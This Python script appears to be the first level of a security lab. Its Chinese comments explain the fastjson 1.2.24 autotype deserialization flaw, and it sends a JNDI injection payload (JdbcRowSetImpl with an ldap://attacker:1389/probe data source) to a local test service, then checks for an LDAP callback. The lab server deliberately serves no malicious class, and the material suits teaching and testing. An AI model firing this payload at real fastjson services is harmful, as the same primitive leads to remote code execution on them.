#!/usr/bin/env python3
"""
L1 · JNDI 探测 —— fastjson 1.2.24（端口 19600）

原理：1.2.24 的 JSON.parseObject 无条件信任 @type。给它一个
com.sun.rowset.JdbcRowSetImpl，再按顺序设置 dataSourceName 和
autoCommit，后者会触发 connect() → InitialContext.lookup(dataSourceName)。

这一关只用 ldap://attacker:1389/probe：attacker 收到 search 但故意
不回 codebase，所以只会留下 LDAP 回连记录，不会真的加载恶意类。
目的就是把"@type 能决定实例化哪个类、并且 setter 有副作用"这件事
用一条事件证明出来。

判据：attacker 的 /events 里出现 base 含 "probe" 的 ldap_search。
"""

from _util import post_json, reset, wait_events, has_search, result

PORT = 19600
PAYLOAD = {
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "ldap://attacker:1389/probe",
    "autoCommit": True,
}


def run():
    reset()
    resp = post_json(PORT, PAYLOAD)
    ok, events = wait_events(lambda es: has_search(es, "probe"))
    # 响应里会看到 fastjson 包装的异常 —— 但 lookup 已经发生。
    detail = "LDAP search(probe)=%s | 目标响应 %.90s" % (ok, resp.replace("\n", " "))
    return result("L1 探测/JNDI", ok, detail)


if __name__ == "__main__":
    raise SystemExit(0 if run() else 1)
